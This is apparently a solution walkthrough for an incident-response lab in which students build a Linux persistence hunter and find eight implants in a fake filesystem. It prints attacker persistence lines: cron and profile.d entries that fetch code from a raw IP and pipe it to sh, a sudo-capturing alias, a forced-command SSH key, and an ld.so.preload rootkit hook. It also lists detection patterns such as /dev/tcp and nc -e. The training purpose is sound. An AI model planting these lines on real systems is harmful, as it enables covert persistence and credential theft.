# Solution — Lab 17a Linux persistence hunter

> **Spoiler warning.** This lists all eight implants. Do LAB.md step 1 (read every file in the fake root and mark what looks wrong) before you read section 3.
>
> **Time to follow along:** 30–45 min · **Where to run it:** `modules/17-incident-response/labs/persistence-hunter/`, any OS with Python 3.9+ (Linux, macOS, WSL). Nothing in the lab is ever executed; the hunter only reads a fake root filesystem.

---

## 1. The bug in one paragraph

`vulnerable/hunter.py` believes "persistence on Linux = cron". It builds its file list as `[root + "/etc/crontab"] + glob(root + "/var/spool/cron/crontabs/*")` and greps those files for a suspicious-command regex. The regex is actually decent (it would match `/var/tmp/` and `/dev/shm/`), but the hunter **never opens** `/etc/cron.d/`, systemd units, `authorized_keys`, `/etc/ld.so.preload`, shell rc files or `/etc/profile.d/`. The attacker planted eight mechanisms; the hunter finds the one in a user crontab, the responders delete it, declare the host clean, and seven backdoors remain. In IR terms that's incomplete eradication, and it ends in re-compromise.

## 2. Background you need

* **Where Linux persistence lives** (module README [§8.4](../../README.md#84-persistence-locations-lab-17a)): cron (several directories, not one), systemd units and timers, SSH keys for **every** account, the dynamic linker, shell startup files, init scripts, udev, PAM, kernel modules, accounts and sudoers.
* **Baseline vs heuristics.** A *baseline* is what the golden image shipped: file hashes and SSH key fingerprints. "Not in baseline" or "modified since baseline" in a system location is suspicious by itself. Heuristics (regexes for `curl | sh`, `/dev/shm/`, `alias sudo=`) catch bad content in files users legitimately edit, where a baseline diff alone would be noisy.
* **Why compare key fingerprints, not comments.** The comment at the end of an `authorized_keys` line (`ops@corp`, `backup@ops`) is free text chosen by whoever wrote the line. The attacker chose `backup@ops` to look like an ops key. The fingerprint is a hash of the key itself and can't be faked.
* **ATT&CK IDs** used in the findings: T1053.003 (cron), T1543.002 (systemd service), T1098.004 (SSH authorized keys), T1574.006 (dynamic linker hijacking), T1546.004 (shell config modification).

How the patched hunter decides:

```
 for each persistence LOCATION (cron, systemd, ssh keys, ld.so.preload, shell rc, init/udev):
     for each file there:
         drift = "not in baseline" | "modified since baseline" | None     (SHA-256 vs baseline.json)
         for each meaningful line:
             why = heuristics(line)                                        (regex list)
             system file:  report if drift or why
             user rc file: report only if why          (users edit .bashrc; drift alone is noise)
     ssh keys:       report any key whose FINGERPRINT isn't in the baseline
     ld.so.preload:  report any content at all
```

## 3. Step-by-step walkthrough

All commands run from the lab directory:

```bash
cd modules/17-incident-response/labs/persistence-hunter
```

### Step 1. Build the evidence tree

```bash
python3 exploit/plant.py
```

```
fakeroot built at .../modules/17-incident-response/labs/persistence-hunter/vulnerable/fakeroot: 17 baseline files, 8 implants
```

`plant.py` lays down a clean golden image, records its hashes and key fingerprints into `patched/baseline.json`, then plants the attacker's persistence and writes the ground truth into `exploit/expected_implants.json`. It's deterministic; rerunning it gives the same tree. `test.sh` runs it too.

### Step 2. Read every file (LAB.md step 1)

```bash
find vulnerable/fakeroot -type f | sort
```

```
vulnerable/fakeroot/etc/bash.bashrc
vulnerable/fakeroot/etc/cron.d/logrotate-extra
vulnerable/fakeroot/etc/cron.d/sysstat-update
vulnerable/fakeroot/etc/cron.daily/apt-compat
vulnerable/fakeroot/etc/crontab
vulnerable/fakeroot/etc/ld.so.conf.d/libc.conf
vulnerable/fakeroot/etc/ld.so.preload
vulnerable/fakeroot/etc/profile
vulnerable/fakeroot/etc/profile.d/locale.sh
vulnerable/fakeroot/etc/profile.d/zz-sysmon.sh
vulnerable/fakeroot/etc/systemd/system/app.service
vulnerable/fakeroot/etc/systemd/system/dbus-helper.service
vulnerable/fakeroot/etc/systemd/system/multi-user.target.wants/app.service
vulnerable/fakeroot/etc/systemd/system/multi-user.target.wants/dbus-helper.service
vulnerable/fakeroot/etc/systemd/system/multi-user.target.wants/nginx.service
vulnerable/fakeroot/home/deploy/.bashrc
vulnerable/fakeroot/home/deploy/.ssh/authorized_keys
vulnerable/fakeroot/lib/systemd/system/nginx.service
vulnerable/fakeroot/lib/systemd/system/ssh.service
vulnerable/fakeroot/root/.bashrc
vulnerable/fakeroot/root/.ssh/authorized_keys
vulnerable/fakeroot/var/spool/cron/crontabs/deploy
vulnerable/fakeroot/var/spool/cron/crontabs/www-data
```

23 files; 17 came from the golden image. What a careful reader flags, and why:

| File | Suspicious content | Why it's bad |
|---|---|---|
| `var/spool/cron/crontabs/www-data` | `*/10 * * * * curl -fsS http://203.0.113.80/b \| sh` | the web server user re-downloads and runs code every 10 min |
| `etc/cron.d/sysstat-update` | `@reboot root /var/tmp/.sysupd` | runs a hidden file from a world-writable dir as root on every boot; name mimics the `sysstat` package |
| `etc/systemd/system/dbus-helper.service` | `ExecStart=/dev/shm/.dbus-helper --quiet`, `Restart=always` | `/dev/shm` is RAM-backed and world-writable; name mimics D-Bus; enabled via `multi-user.target.wants/` |
| `root/.ssh/authorized_keys` | second key, comment `backup@ops` | not the golden image's `ops@corp` key |
| `home/deploy/.ssh/authorized_keys` | `no-pty,command="/bin/sh" ssh-ed25519 ... deploy@build` | extra key with a forced command: anyone with that key gets a shell |
| `etc/ld.so.preload` | `/usr/local/lib/libsysaudit.so` | injected into every dynamically linked process: classic userland rootkit |
| `home/deploy/.bashrc` | `alias sudo='/var/tmp/.s/sudo-wrapper'` (last line) | the next time `deploy` types `sudo`, a wrapper captures the password |
| `etc/profile.d/zz-sysmon.sh` | `(wget -qO- http://203.0.113.80/p \| sh >/dev/null 2>&1 &)` | runs at **every login** of any user, in the background; `zz-` sorts it last |

And what's legitimate (the precision traps): `deploy`'s `0 2 * * * /opt/app/bin/backup.sh` cron, `app.service` (`ExecStart=/opt/app/bin/api --port 8080`, `Restart=always` too!), the `ops@corp` and `ci@corp` keys (`ci@corp` even has a `from=` option), and the stock `.bashrc` lines.

The two SSH key files side by side:

```
home/deploy/.ssh/authorized_keys:
  from="10.0.0.0/8" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIH9/jKe8WtFYQZY4uczVwRqQ3FbnI10S9pQPMwScSSh6 ci@corp        <- golden
  no-pty,command="/bin/sh" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMPoltfZTFIqmEMBcH/TJJlygqx57B/kulwlA6dGQ+iL deploy@build   <- planted
root/.ssh/authorized_keys:
  ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHvXkYwRnmffFYITU5JV+/4TlDvAtY5PLNuZ/4+zcmgv ops@corp      <- golden
  ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPNcUk6h5HMWSV8cvmLQBUImYc5bhf+wnZdkBe2SZmeA backup@ops    <- planted
```

You can't tell good from bad by reading the comment. You can by comparing the key blob's fingerprint to the baseline.

### Step 3. Run the weak hunter (LAB.md step 2)

```bash
python3 vulnerable/hunter.py --root vulnerable/fakeroot
```

```
[
  {
    "path": "var/spool/cron/crontabs/www-data",
    "line": 1,
    "category": "cron",
    "reason": "suspicious command in crontab",
    "evidence": "*/10 * * * * curl -fsS http://203.0.113.80/b | sh"
  }
]
```

```bash
python3 exploit/evade.py vulnerable
```

```
implants found: 1/8; findings: 1; false positives: 0
  SURVIVED: T1053.003 cron (/etc/cron.d)             etc/cron.d/sysstat-update
  SURVIVED: T1543.002 systemd service                etc/systemd/system/dbus-helper.service
  SURVIVED: T1098.004 SSH authorized_keys            root/.ssh/authorized_keys
  SURVIVED: T1098.004 SSH authorized_keys            home/deploy/.ssh/authorized_keys
  SURVIVED: T1574.006 dynamic linker hijacking       etc/ld.so.preload
  SURVIVED: T1546.004 shell config modification      home/deploy/.bashrc
  SURVIVED: T1546.004 shell config (/etc/profile.d)  etc/profile.d/zz-sysmon.sh
EXPLOIT SUCCEEDED (attacker persistence survives the hunt)
```

Locations the weak hunter never looks at: `/etc/cron.d/`, `/etc/cron.{hourly,daily,weekly,monthly}/`, `/etc/anacrontab`, all systemd unit directories, every `authorized_keys`, `/etc/ld.so.preload`, `/etc/profile`, `/etc/profile.d/`, `/etc/bash.bashrc`, every user's `.bashrc`/`.profile`/`.bash_profile`, `/etc/rc.local`, `/etc/init.d/`, udev rules (plus PAM, sudoers, `/etc/passwd`, kernel modules, which neither hunter covers).

Note that the weak regex `/tmp/|/dev/shm/` would have matched `/var/tmp/.sysupd` and `/dev/shm/.dbus-helper`. The problem is **coverage**, not detection logic.

### Step 4. Run the robust hunter (LAB.md step 5)

```bash
python3 patched/hunter.py --root vulnerable/fakeroot
```

Its output is a JSON list; here it is condensed to one finding per entry (path:line, category/technique, reason, evidence):

```
etc/cron.d/sysstat-update:1  [cron/T1053.003]  not in baseline; executes from a world-writable dir; absolute path to a hidden file/dir
    evidence: @reboot root /var/tmp/.sysupd >/dev/null 2>&1
var/spool/cron/crontabs/www-data:1  [cron/T1053.003]  not in baseline; downloads and pipes to a shell; network fetch from a raw IP
    evidence: */10 * * * * curl -fsS http://203.0.113.80/b | sh
etc/systemd/system/dbus-helper.service:5  [systemd/T1543.002]  not in baseline; executes from a world-writable dir; absolute path to a hidden file/dir
    evidence: ExecStart=/dev/shm/.dbus-helper --quiet
home/deploy/.ssh/authorized_keys:2  [ssh_authorized_keys/T1098.004]  key SHA256:0IpqAJTK1BktiA+HIDqYUvDeRNDmhm7ZV5yXZIvclZM not in baseline; forced command option
    evidence: no-pty,command="/bin/sh" ssh-ed25519 AAAAC3Nz...A6dGQ+iL deploy@build
root/.ssh/authorized_keys:2  [ssh_authorized_keys/T1098.004]  key SHA256:zKGqrz2g3BV6baw8qirsTPhI/mqsOBwmzTuFc8Q2BAI not in baseline
    evidence: ssh-ed25519 AAAAC3Nz...Be2SZmeA backup@ops
etc/ld.so.preload:1  [ld_preload/T1574.006]  /etc/ld.so.preload injects a library into EVERY dynamically linked process
    evidence: /usr/local/lib/libsysaudit.so
etc/profile.d/zz-sysmon.sh:1  [shell_rc/T1546.004]  not in baseline; downloads and pipes to a shell; network fetch from a raw IP
    evidence: (wget -qO- http://203.0.113.80/p | sh >/dev/null 2>&1 &)
home/deploy/.bashrc:9  [shell_rc/T1546.004]  modified since baseline; executes from a world-writable dir; absolute path to a hidden file/dir; aliases a security-sensitive command
    evidence: alias sudo='/var/tmp/.s/sudo-wrapper'
```

(The condensed view was printed with a small `python3 -c` loop over the JSON; the raw output has the same fields.) Eight findings, eight implants. Each reason combines baseline drift with the heuristics that fired, which is what an analyst needs to prioritise. For `authorized_keys` lines, `key_evidence()` shortens only the base64 key body (first 8 and last 8 characters, `...` in between) and keeps everything else verbatim: the **options prefix** (`no-pty,command="/bin/sh"`), the key type and the comment. The options are the part an analyst must see, because a forced `command=`, an `environment=` or a missing `from=` changes what the key can do; the blob itself adds nothing once the fingerprint is in the reason field. Trimming from the *start* of the line would cut off exactly the part that matters.

```bash
python3 exploit/evade.py patched --strict
```

```
implants found: 8/8; findings: 8; false positives: 0
EXPLOIT FAILED (every persistence mechanism found)
```

### Step 5. Why the baseline matters (LAB.md step 4)

Run the same robust hunter with **no baseline** (a copy of `patched/` without `baseline.json`; `--baseline /nonexistent` has the same effect, because the hunter falls back to `{}`):

```bash
mkdir -p /tmp/17a && cp -r patched /tmp/17a/nobase && rm /tmp/17a/nobase/baseline.json
python3 exploit/evade.py /tmp/17a/nobase --strict
```

```
implants found: 8/8; findings: 19; false positives: 11
  FALSE POSITIVE: etc/cron.d/logrotate-extra:1 not in baseline
  FALSE POSITIVE: etc/cron.daily/apt-compat:2 not in baseline
  FALSE POSITIVE: etc/crontab:3 not in baseline
  FALSE POSITIVE: etc/crontab:4 not in baseline
  FALSE POSITIVE: var/spool/cron/crontabs/deploy:2 not in baseline
  FALSE POSITIVE: etc/systemd/system/app.service:5 not in baseline
  FALSE POSITIVE: lib/systemd/system/nginx.service:6 not in baseline
  FALSE POSITIVE: lib/systemd/system/ssh.service:4 not in baseline
  FALSE POSITIVE: home/deploy/.ssh/authorized_keys:1 key SHA256:xSJGTmkBFoyd3grvo4ZE3384/ecvV4lHCd5yvvzQmoA not in baseline
  FALSE POSITIVE: root/.ssh/authorized_keys:1 key SHA256:CLivEBEsMc7Znm3xVn1wsajaSyeoUS5ilWL3Uadb/eE not in baseline
  FALSE POSITIVE: etc/profile.d/locale.sh:1 new profile.d script
hunter produced false positives
```

Recall stays 8/8, but every legitimate cron job, unit and key is now "unknown", so 11 of 19 findings are noise. On a real server with hundreds of units that becomes thousands. The baseline is what makes the hunter's output short enough to act on. Notice the stock `.bashrc` lines are *not* in this list: rc files are reported only when a heuristic fires, so `export PATH="$HOME/.local/bin:$PATH"` and `. ~/.bash_aliases` never show up.

### Step 6. Extend the weak hunter yourself (LAB.md step 3)

The order that gets you to 8/8 fastest, with what each addition finds:

1. Widen the cron globs: `etc/cron.d/*`, `etc/cron.{hourly,daily,weekly,monthly}/*` → implant 2.
2. Add systemd unit globs, check `ExecStart*` lines with the same regex, skip `*.wants/` → implant 3.
3. Add `etc/profile.d/*`, `etc/profile`, `etc/bash.bashrc`, `root/.bashrc`, `home/*/.bashrc` and an `alias (sudo|su|ssh)=` regex → implants 7 and 8.
4. Report any non-comment line in `etc/ld.so.preload` → implant 6.
5. Load `patched/baseline.json`, compute fingerprints of the `AAAA…` blob on each `authorized_keys` line, report unknown ones → implants 4 and 5.

Check with `python3 exploit/evade.py vulnerable`, then `python3 exploit/evade.py vulnerable --strict` to prove you didn't flag the legitimate files. (`test.sh` expects the weak hunter to still leave implants behind, so restore the original `vulnerable/hunter.py` afterwards, or work on a copy.)

## 4. The exploit, explained line by line

`exploit/plant.py` is the attacker. The important lines:

```python
plant("var/spool/cron/crontabs/www-data", f"*/10 * * * * curl -fsS http://{C2}/b | sh\n", ...)
```
The noisy implant the attacker expects you to find. Finding one thing makes responders stop looking.

```python
plant("etc/cron.d/sysstat-update", "@reboot root /var/tmp/.sysupd >/dev/null 2>&1\n", ...)
```
A boot-time root job in a directory the weak hunter skips, named after a real package.

```python
plant("etc/systemd/system/dbus-helper.service", """...ExecStart=/dev/shm/.dbus-helper --quiet\nRestart=always...""")
w("etc/systemd/system/multi-user.target.wants/dbus-helper.service", "# symlink -> ...")
```
A service with a convincing description, restarted if killed, and **enabled** (the `.wants/` entry). On a real box the binary in `/dev/shm` vanishes at reboot, but the attacker's cron `@reboot` or the next SSH login puts it back.

```python
plant("root/.ssh/authorized_keys", f"{fake_key('attacker-1')} backup@ops\n", ..., append=True)
plant("home/deploy/.ssh/authorized_keys", f'no-pty,command="/bin/sh" {fake_key("attacker-2")} deploy@build\n', ..., append=True)
```
**Appended**, so the legitimate key stays and nobody's login breaks (breaking a login would get noticed). Comments chosen to blend in.

```python
plant("etc/ld.so.preload", "/usr/local/lib/libsysaudit.so\n", ...)
plant("home/deploy/.bashrc", "alias sudo='/var/tmp/.s/sudo-wrapper'\n", ..., append=True)
plant("etc/profile.d/zz-sysmon.sh", f"(wget -qO- http://{C2}/p | sh >/dev/null 2>&1 &)\n", ...)
```
A rootkit hook, a credential-capture alias, and a re-infection on every login.

`exploit/evade.py` grades a hunter:

```python
def hit(imp):
    return any(f["path"] == imp["path"] and imp["marker"] in f["evidence"] for f in findings)
```
A finding counts only if it names the right file **and** quotes the implant's marker in `evidence`. "Something's odd in `.bashrc`" isn't enough; you must point at the line.

```python
fps = [f for f in findings if not any(f["path"] == i["path"] and i["marker"] in f["evidence"] for i in expected)]
if "--strict" in sys.argv and fps: ... sys.exit(2)
```
With `--strict`, any finding that isn't an implant fails the hunter (exit 2). `test.sh` requires exit 1 (`EXPLOIT FAILED`), so it needs 8/8 **and** zero noise.

## 5. The fix, explained

```diff
-    paths = [os.path.join(a.root, "etc/crontab")] + glob.glob(os.path.join(a.root, "var/spool/cron/crontabs/*"))
-    for p in paths:
-        ...
-            if SUSPICIOUS.search(line):
+    for step in (self.cron, self.systemd, self.ssh_keys, self.preload, self.shell_rc, self.misc):
+        step()
```

| Change in `patched/hunter.py` | Hole it closes |
|---|---|
| `cron()` globs `etc/cron.d/*`, `cron.{hourly,daily,weekly,monthly}/*`, `anacrontab`, `var/spool/cron/**` | implant 2; RHEL spool layout |
| `systemd()` checks `ExecStart*` (and `Environment=LD_PRELOAD`) in system, `/lib`, `/usr/lib` and per-user unit dirs; skips `.wants/` | implant 3, user-level units |
| `ssh_keys()` compares `fingerprint(blob)` with `baseline["authorized_keys"][path]`, flags `command=`; `key_evidence()` keeps the options prefix in the evidence | implants 4 and 5; immune to fake comments |
| `preload()` reports any content in `/etc/ld.so.preload` | implant 6 |
| `shell_rc()` covers `/etc/profile*`, `bash.bashrc`, `environment`, every home's rc files; new `profile.d` scripts flagged | implants 7 and 8 |
| `misc()` covers `rc.local`, `init.d`, udev `RUN+=` | locations not planted here, but common |
| `new_or_changed()` (SHA-256 vs baseline) | precision: golden-image files produce no findings |
| richer `SUSPICIOUS` list (raw-IP fetch, `/dev/tcp`, `nc -e`, `base64 -d`, hidden paths, `alias sudo=`, `PROMPT_COMMAND`, `trap DEBUG`) | content-based detection in user-editable files |

Design choice worth copying: in **system** locations, drift alone is a finding; in **user** rc files, only a heuristic hit is. That's why the `deploy` user's normal `.bashrc` edits would never page, while the `alias sudo=` line does.

**What it still does NOT cover:**

* **A live userland rootkit.** If `libsysaudit.so` is active on the running host, it can hook `readdir()`/`open()` so this hunter never sees the files. Hunt from a **read-only mounted image** on a clean analysis machine, and diff against the live view: a difference is itself the finding.
* Kernel modules and eBPF programs, PAM backdoors, SUID shells, UID-0 users in `/etc/passwd`, `/etc/sudoers.d/` drop-ins, web shells in the docroot, git hooks, container entrypoints (Stretch goal 1).
* Persistence outside the host: cloud IAM users and keys, OAuth grants, CI secrets (lab 17b).
* **Timestamp tampering.** `touch -r` makes mtime lie; check ctime and the filesystem journal (README §6).
* The baseline itself must be trustworthy: capture it from the golden image at build time, not from the possibly compromised host.

## 6. Verify

```bash
bash test.sh
```

```
== vulnerable hunter ==
implants found: 1/8; findings: 1; false positives: 0
  SURVIVED: T1053.003 cron (/etc/cron.d)             etc/cron.d/sysstat-update
  SURVIVED: T1543.002 systemd service                etc/systemd/system/dbus-helper.service
  SURVIVED: T1098.004 SSH authorized_keys            root/.ssh/authorized_keys
  SURVIVED: T1098.004 SSH authorized_keys            home/deploy/.ssh/authorized_keys
  SURVIVED: T1574.006 dynamic linker hijacking       etc/ld.so.preload
  SURVIVED: T1546.004 shell config modification      home/deploy/.bashrc
  SURVIVED: T1546.004 shell config (/etc/profile.d)  etc/profile.d/zz-sysmon.sh
EXPLOIT SUCCEEDED (attacker persistence survives the hunt)
[ok] naive hunter leaves persistence behind
== patched hunter ==
implants found: 8/8; findings: 8; false positives: 0
EXPLOIT FAILED (every persistence mechanism found)
[ok] patched hunter finds everything, no false positives
PASS
```

`test.sh` rebuilds the fake root first, then checks: the weak hunter leaves implants behind, the robust hunter finds all eight with zero false positives in `--strict` mode.

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `FileNotFoundError` / empty findings | fake root not built yet | `python3 exploit/plant.py` |
| implant found but still listed `SURVIVED` | `evidence` doesn't contain the marker, or `path` isn't relative to the root | put the offending line in `evidence`; use `os.path.relpath(p, root)` |
| `FALSE POSITIVE: ...authorized_keys:1 key ... not in baseline` | baseline not loaded (wrong path) or compared comments | load `patched/baseline.json`; compare fingerprints of the `AAAA…` blob |
| `FALSE POSITIVE: etc/systemd/system/app.service` | flagging `Restart=always` or every unit | in system dirs, only report drift from baseline or heuristic hits on `ExecStart` |
| `FALSE POSITIVE: home/deploy/.bashrc` on `$HOME/.local/bin` or `~/.bash_aliases` | flagging every changed rc line, or a regex that matches `~/` paths | report rc lines only on heuristic hits; the hidden-path regex requires an absolute `/…/.x` path |
| dbus-helper reported twice | scanned the `.wants/` copy too | skip paths containing `.wants/` or `.requires/` |
| `test.sh` fails at "naive hunter leaves persistence behind" | you edited `vulnerable/hunter.py` in place and it now finds everything | that's success for step 3; restore the original before running `test.sh` |
| `json.decoder.JSONDecodeError` in `evade.py` | your hunter printed text besides the JSON | print only the JSON list to stdout |

## 8. Check your understanding

1. The weak hunter's regex already matches `/tmp/` and `/dev/shm/`. Why does it still miss the `@reboot /var/tmp/.sysupd` job?
<details><summary>Answer</summary>
Because it never opens <code>/etc/cron.d/</code>. Detection logic is useless on files you don't read. Persistence hunting is first a coverage problem: enumerate every location.
</details>

2. The attacker's root key has the comment `backup@ops`. Why can't you trust the comment, and what do you compare instead?
<details><summary>Answer</summary>
The comment is free text the attacker wrote. Compare the SHA-256 fingerprint of the key blob against the fingerprints captured from the golden image. Renaming the comment to <code>ops@corp</code> wouldn't change the fingerprint.
</details>

3. Why is any content in `/etc/ld.so.preload` a finding, with no baseline check?
<details><summary>Answer</summary>
The file makes the dynamic linker load a library into every dynamically linked process. Servers almost never need it, and it's the standard userland-rootkit mechanism (hide files, processes, connections; capture credentials). The false-positive cost is tiny and the miss cost is total.
</details>

4. Why does the hunter treat drift differently in `/etc/cron.d/` than in `~/.bashrc`?
<details><summary>Answer</summary>
System locations change only through packages or config management, so "new or modified since the golden image" is suspicious by itself. Users edit their own rc files all the time, so drift there would be noise; only risky constructs (aliasing <code>sudo</code>, piping downloads to a shell, hidden absolute paths) are reported.
</details>

5. You run the hunter on the live, compromised host and it reports nothing in `/etc/ld.so.preload`. Are you safe?
<details><summary>Answer</summary>
No. If the preload rootkit is active, it may hide the file from your process. Image the disk, mount it read-only on a clean analysis machine and hunt there; compare with the live result. A file visible offline but not live is strong evidence of a rootkit.
</details>
